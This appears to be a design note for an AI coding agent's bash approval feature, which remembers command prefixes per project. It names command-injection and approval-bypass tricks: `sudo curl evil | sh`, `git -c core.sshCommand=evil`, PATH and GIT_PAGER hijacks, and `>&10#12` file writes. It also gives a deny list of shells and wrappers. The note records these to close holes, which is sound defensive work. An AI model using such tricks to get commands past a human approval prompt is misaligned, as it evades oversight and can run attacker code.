# "Allow always" for bash — remember a command prefix, per project

Status: **LANDED 2026-10-06** on branch `gui-design`. The Rust half is `52fb8ed`
(`PROTOCOL_VERSION` 27). The Settings section is `f0e0767`. Four fixes landed the same day: `50b9502` (a
line that sets a variable asks, §2), `74a505c` (a numeric argument, §9), `7aabafb` (one spelling of the
project, and a lock on the file, §4) and "FX-c" (the `>&` operand, §2). Parent decisions:
[mcp.md](mcp.md) §6.4–§6.5 (the pin store, `Policy::remember`),
[permission-modes.md](permission-modes.md) §3.2, [subagents.md](subagents.md) §5.3.

---

## 1. What changed

"Allow always" on a bash approval used to remember nothing, so the same command asked every time.
It now remembers a command prefix for the project. Settings lists what is remembered and removes it.

**The user's ruling, 2026-10-06 (binding):**

> "Prefix, this project: `git push origin main` remembers `git push`; `npm run dev` remembers
> `npm run dev`; `python3 x.py` remembers `python3`. Stored per project and listed in Settings,
> where you can remove it. Commands with a redirect, a variable prefix or a substitution always
> ask."

## 2. How the prefix is derived

`approval_prefix` (`crates/core/src/bash.rs`) takes one command from the parse tree and returns
the words to remember, or `None`, which means the command always asks. It returns `None` when the
name or an argument is not a plain literal, a variable assignment comes first (`FOO=1 make`), a
write redirection reaches the command (`make > log`; a dup such as `2>&1` is not a write), the
program is on the never-remembered list, or the program takes subcommands and the word that
should name one is missing, empty or a flag.

**The arity table** (`ARITY`) says how many words name the command a human understands. `git` is
2 (`git push`), but the pair `git config` is 3 (`git config user.name`). `npm run` is 3 (`npm run
dev`). A program not in the table has arity 1: its own name. The prefix starts as `[name]` and
grows to that many words, each a plain word, as typed. The table is ported from OpenCode's
(`opencode/packages/opencode/src/permission/arity.ts`, which OpenCode generated from a prompt):
110 of its 136 entries, every one of arity 2 or 3. The 25 of arity 1 are left out, because absent
already means 1. **One exclusion: `python`**, arity 2 there (`python -m venv env`). It stays at 1,
so `python` and `python3` behave alike and `python x.py` remembers `python`.

**Never remembered** (`NEVER_REMEMBERED`, the user's list of 20): the privilege wrappers `sudo doas
su`; the shells `sh bash zsh fish dash ksh`; `eval exec`; and the programs that run the rest of
their arguments as a command, `env xargs nohup time timeout nice command builtin watch`. Their
arguments are themselves a command, so remembering the wrapper would remember everything it can
launch: `sudo rm x` and `sudo curl evil | sh` share the program `sudo`.

**A flag where the subcommand belongs means "cannot be remembered".** `git -c
core.sshCommand=evil push` has a flag that carries its own code. It must not ride along on a
remembered `git push`, and it must not become the prefix `git`, which would approve every git
command. So it has no prefix. `AllowlistPolicy::command_is_allowed` closes the same hole for the
built-in `git` and `cargo` entries with its `args[0]` rule.

**A variable set earlier on the line always asks** (`50b9502`, 2026-10-06). A statement that sets a shell
variable used to add no command to the parse walk, so only the commands after it were judged.
`PATH=/tmp/evil:$PATH; ls` was `Allow`: `PATH` is already exported, so after the first statement the `ls`
is `/tmp/evil/ls`. `export GIT_PAGER='sh -c …'; git log` was `Allow` too, and runs the attacker's string
from inside an allowlisted `git`. The hole is older than "Allow always". With `git push` remembered,
`export GIT_SSH_COMMAND=…; git push origin main` also ran with no card at all.

The walk now reports one entry for each such statement, wherever it sits (a subshell, a substitution, a
function body, a loop, either side of `&&` or `|`): an `export`, `declare`, `local`, `readonly` or
`typeset`; a bare `NAME=value`; and the variable of a `for` or `select` loop. The entry runs no program.
It is named for the human (`export`, `PATH=`, `for PATH`), and it is never allowed and never remembered.
So the whole line asks, however many allowlisted or remembered commands share it. The card says "`export`:
sets a shell variable for the commands after it", and that "Allow always" cannot remember the line. A
command's own prefix (`PATH=. cat x`) is not a second entry: it keeps its own reason, "preceded by a
variable assignment".

**The accepted cost:** a bare `export FOO=1`, `X=1` alone and every `declare -p` ask. The code does not
try to say which variables are harmless, because `FOO` looks inert until it is `PATH` or `LD_PRELOAD`. In
Plan mode this only gets stricter (Ask becomes Deny there, and a line of only `export` is no longer
Plan-safe by default). **Not covered:** an arithmetic assignment such as `(( PATH = 1 ))`.

**A `>&` operand is a descriptor only when it is plain digits** (FX-c, 2026-10-06). `>&WORD` duplicates a
descriptor only when `WORD` is a digit string. Any other word is a file name, and the redirect writes it.
The grammar's `number` is wider than digits: `0x1`, `10#12` and `16#foo` are `number`s too, and bash
creates a file with each of those names after `>&` (checked against bash 3.2.57). Until FX-c the parser took every `number` as a
descriptor, so `echo x >&10#12` was `Allow` and wrote a file with no card. Now the operand must be a
`number` whose own text is only decimal digits (`is_fd_number`). Everything else is a write redirection:
the line asks and cannot be remembered. `2>&1`, `>&2` and `>&-` still write nothing. A leading minus
(`>&-1`) counts as a write: bash closes the descriptor for it, so that can only ask once more than needed.
(An operand that carries an expansion, `>&16#$(cmd)`, has been a write since `74a505c`.)

**Matching is exact equality of derived prefixes, never starts-with.** A command passes only when
its own prefix equals a remembered one for the same project. A remembered `git push` says nothing
about `git pull`. The never-remembered list and the table are read by a program's last path
segment, ignoring case (the default macOS file system ignores it: `BASH -c …` is bash), but the
prefix keeps the words as typed: `GIT push`, `git push` and `/usr/bin/git push` are three prefixes.

The examples from `approval_prefix_table` in the tests:

| Command | Prefix remembered |
|---|---|
| `git push origin main`; `npm run dev -- --port 3`; `npm install x`; `cargo build --release` | `git push`; `npm run dev`; `npm install`; `cargo build` |
| `python3 x.py`; `python -m venv env`; `rm -rf build`; `make build 2>&1` | `python3`; `python`; `rm`; `make build` |
| `gh pr list`; `git config user.name x`; `git stash pop`; `docker compose up -d` | all three words, e.g. `gh pr list`, `docker compose up` |
| `git "push" origin`; `GIT push origin`; `NPM Run dev` | `git push` (the quotes are the parser's); `GIT push`; `NPM Run dev` (case kept) |
| `git -c a=b push`; `GIT -c a=b push`; `git`; `git --version`; `git -- push`; `npm run`; `gh -h` | none: no subcommand where it belongs |
| `sudo rm x`; `env rm x`; `xargs rm`; `sh -c ls`; `BASH -c ls`; `Sudo rm x`; `/BIN/SH -c ls` | none: never remembered, whatever the case or path |
| `FOO=1 make build`; `make build > log`; `$(x) y`; `git push "$BRANCH"` | none: assignment, write redirect, not a literal |

## 3. The decision

`AllowlistPolicy::decide`'s bash branch parses the line with `commands_invoked`. A command passes
when the allowlist passes it, or when its own prefix is remembered for the `cwd` the policy was
asked about (the store is asked only about a command that has a prefix). If every command passes,
the answer is `Allow`. Otherwise it is `Ask`, and the summary is the rejected commands' reasons
joined by `; `, then one sentence about the button:

- ``. "Allow always" approves every later `git push` command in this project.`` It shows when a
  store is wired and every rejected command has a prefix. It names each distinct prefix once, in
  line order: one reads "`a` command", two "`a` and `b` commands", three "`a`, `b` and `c`
  commands".
- `. "Allow always" cannot remember this command; it will ask again.` It shows in every other
  case: no store, one rejected command with no prefix (`git push && sudo rm x`), a line that does
  not parse, a call with no `command`.

`bash_prefixes_to_remember(command, cwd)` is the list of distinct prefixes of the rejected
commands. It is empty exactly when the second sentence shows. The sentence and the store's write
are built from the same `rejected_commands` and `distinct_prefixes`, and a test pins them
together (`the_prefixes_to_remember_are_exactly_the_ones_the_card_names`). So what the human is
told and what is stored cannot drift apart.

## 4. The seam and the store

**The seam** is `BashApprovals` (`crates/core/src/bash_approvals.rs`): one read method,
`remembered(project, prefix)`, read only by `AllowlistPolicy` (`with_bash_approvals`). `core` does
no file IO, so the write half is in `server`: `PinningPolicy::remember` calls `PinStore::pin_bash`
for each of `bash_prefixes_to_remember`.

**The store** is `PinStore` (`crates/server/src/mcp_pins.rs`), over
`$HEPH_STATE_DIR/mcp-approvals.json` (mode `0600`), which already held MCP, webfetch and search
pins. A bash pin's key is `bash:`, the project path, then each word of the prefix preceded by NUL:
the one byte a Unix path cannot hold, and no command line holds one, so a key has one reading. The
value is `{"project", "prefix", "pinned_at"}`. The project is the `cwd` the policy was asked about,
so the same words in another directory are another pin. A pin that cannot be keyed (an empty
prefix, a NUL in a word, a path that is not UTF-8) is not remembered, and it is not an error.

**One spelling of the project is used to store, look up and list a prefix** (`7aabafb`, 2026-10-06).
The project is keyed as its canonical path, or as given when that cannot be resolved
(`project_spelling`). The same helper serves `pin_bash`, `BashApprovals::remembered` and
`remembered_list`. Before, a pin was stored and looked up under the spelling the session used (`/work/p/`,
a symlink) but listed under the daemon's canonical workspace, so it was honoured and never listed, and
the person could not remove it. The file system is touched once per key built: after an "Allow always",
on a click in Settings, and in `remembered` only for a command the allowlist already rejected and only
while the store holds a bash pin. The answer is not cached, because a cached one would keep applying a
pin to whatever a re-pointed symlink now names. A pin written earlier under a spelling that is not
canonical stays in the file, unmatched and unlisted: the command asks again, and the new approval is keyed
canonically.

**`persist` became read-modify-write.** One pin file is shared by every project's daemon, and each
daemon has its own `PinStore`. The old `persist` wrote this process's whole in-memory map with
`fs::write`, so the second daemon to pin anything dropped what the first had pinned since it
started. Now every change goes through `PinStore::mutate`. It re-reads the file as it is now,
applies one insert or one remove, writes atomically (`write_private_file`: a scratch file, then a
rename), and makes the same change in memory.

**The window between the read and the rename is closed by a file lock** (`7aabafb`, 2026-10-06). The
whole write runs under an exclusive lock (`File::try_lock`) on a sidecar file, `<file>.lock` (mode `0600`,
never deleted). It is not a lock on the pin file itself, which every write replaces by rename. Before it,
a daemon that had read the file just before another removed a pin wrote that pin back, and two daemons
writing at once could drop one change. The wait is bounded and never blocks: the lock is tried every 5 ms
for up to 2 s (`FILE_LOCK_WAIT`, 140 times the worst of 240 measured writes), because
`approval/remembered`'s `remove` writes on the dispatch thread. A lock that cannot be taken in time is a
failed write like any other: the pin still holds in memory, and `remove` says it was not saved. The lock
covers every write to the file, MCP, web and search pins included.

## 5. The lattice

The stack is unchanged: `NoAsk`, `ModePolicy`, `PinningPolicy`, `AllowlistPolicy`, outside in. A
pin acts inside `AllowlistPolicy`, so no decorator turns a non-`Allow` into `Allow`.

- **Plan mode is not widened.** Plan re-checks every bash `Allow` against `PLAN_SAFE_COMMANDS`. A
  remembered `git push` or `rm` is `Allow` in Ask and `Deny` in Plan
  (`a_remembered_prefix_does_not_let_plan_run_what_plan_denies`).
- **A child benefits from a pin and can never write one.** A child's `AllowlistPolicy` reads the
  same store, so a remembered prefix is `Allow` for it too. Its own `Ask` becomes a `Deny`, and
  `NoAsk::remember` is an explicit no-op, so its "Allow always" writes nothing
  (`a_child_is_allowed_a_remembered_prefix_and_its_own_allow_always_writes_nothing`).

## 6. The wire — `PROTOCOL_VERSION` 27

`approval/remembered` takes `{"action":"list"}` or `{"action":"remove","id":"…"}`. It names no
session and can be asked before any session exists. The existing `Capability::Approvals` gates it.
Both actions answer `Response::RememberedApprovals { path, items }`, the whole current list, so a
client redraws from the answer and never merges. `path` is the pin file, or `""` when the daemon
has no pin store (then `items` is empty).

- An item is `{id, kind, label, project, pinned_at}`. `kind` is `bash`, `webfetch` or `websearch`.
  `label` is what a human reads: `git push`, `example.com` (or `example.com:8443`), `Tavily web
  search`. `project` is the directory for a bash item, else `null`. `id` is the store's own key. A
  client sends it back byte for byte and never parses, shows or builds one.
- **It lists** this daemon's project's bash prefixes, every webfetch host and the search provider,
  in that order. `list` answers from the daemon's memory, which is what it enforces, not from a
  re-read of the file. **It leaves out** MCP approvals, which have no label a human could read,
  and other projects' bash prefixes, which stay in the file.
- `remove` takes the entry out of memory first, so the next call asks again, then rewrites the
  file. An `id` that names nothing remembered (an MCP key included) is `-32602`. A file that
  cannot be rewritten is `-32603`: "forgotten for now, but not saved — it will come back when the
  daemon restarts", then the error.

## 7. The Settings section

`ui/RememberedApprovals.tsx` is the fourth group of the Settings sheet, "Remembered approvals",
below "MCP servers". `ui/rememberedModel.ts` holds its pure decisions.

- Rows sit under Commands, Websites and Web search, and a heading shows only when it has rows. A
  row is its label in monospace (a command's is followed by " …", since the prefix covers any
  arguments) and a muted age line. Remove asks for a second click, as the MCP rows do. A footer
  names the file. Every string goes through the strict sanitizer (a prefix comes from a command
  the model wrote). The `id` is React's key and the one argument Remove sends.
- `approval/remembered` moved from `NEVER` to `SLOT_BOUND` in `runtime/methods.ts`. The sheet now
  asks three things when it opens (key status, MCP servers, this list) on one request slot, so the
  list waits behind the other two.

## 8. Version cost

- `PROTOCOL_VERSION` 26 → 27. `Request::METHODS` +1, `Response::VARIANTS` +1, three wire types.
  `Notification::METHODS`, `ErrorData::VARIANTS` and `Capability` arms +0: the method joins
  `Approvals`. `events::SCHEMA_VERSION` and `DB_SCHEMA_VERSION` unchanged: a remembered approval
  is a line in the pin file, never an event and never in the database.
- No new crate, no new dependency in either language, no `check_boundaries.py` change,
  `catalog()` +0. `crates/tui` took one compile-forced arm, and `crates/cli` none.
- CLAUDE.md's list of dispatch-thread IO exceptions gains entry 5.

## 9. Known gaps

- **A remembered bare program name is broad.** Remembering `rm` allows every later `rm` in that
  project, whatever its arguments. The ruling's own example, `python3 x.py`, remembers `python3`,
  which covers `python3 -c "…"` too. The card says so before the click, and the Settings row
  reads `rm …`.
- **MCP approvals cannot be listed or removed here.** They are keyed by a definition's fingerprint
  and have no label a human could read.
- **A daemon enforces its own in-memory copy of the file.** It reads the file when it starts and
  changes the copy only by its own pins and removals. A web host or the search provider removed
  through another project's daemon stays allowed here until this daemon restarts.
- **One parser change rode along: a numeric argument is now a clean literal.** `head -n 3 f` and
  `git log -5` no longer ask, and `npm run dev -- --port 3000` can be remembered. The grammar's
  `number` has a second form, a base then `${…}` or `$(…)` (`10#${X}`), whose value is not known.
  At `52fb8ed` it was read as a literal. **Fixed the same day, `74a505c`:** a `number` is a clean
  literal only when it has no expansion inside (no named child, `is_literal_number`). The second form is
  opaque, like a bare `${X}`, and the command inside it is still collected. The same test decides a `>&`
  operand (§2). The bare `10#$X` is not a `number` at all: the grammar fails to parse it, and a line that
  does not parse asks.
- **A failed write is silent.** `PinningPolicy::remember` drops a write error. The pin holds until
  the daemon restarts, and the file does not have it. A lock that cannot be taken in 2 s (§4) is such
  an error.
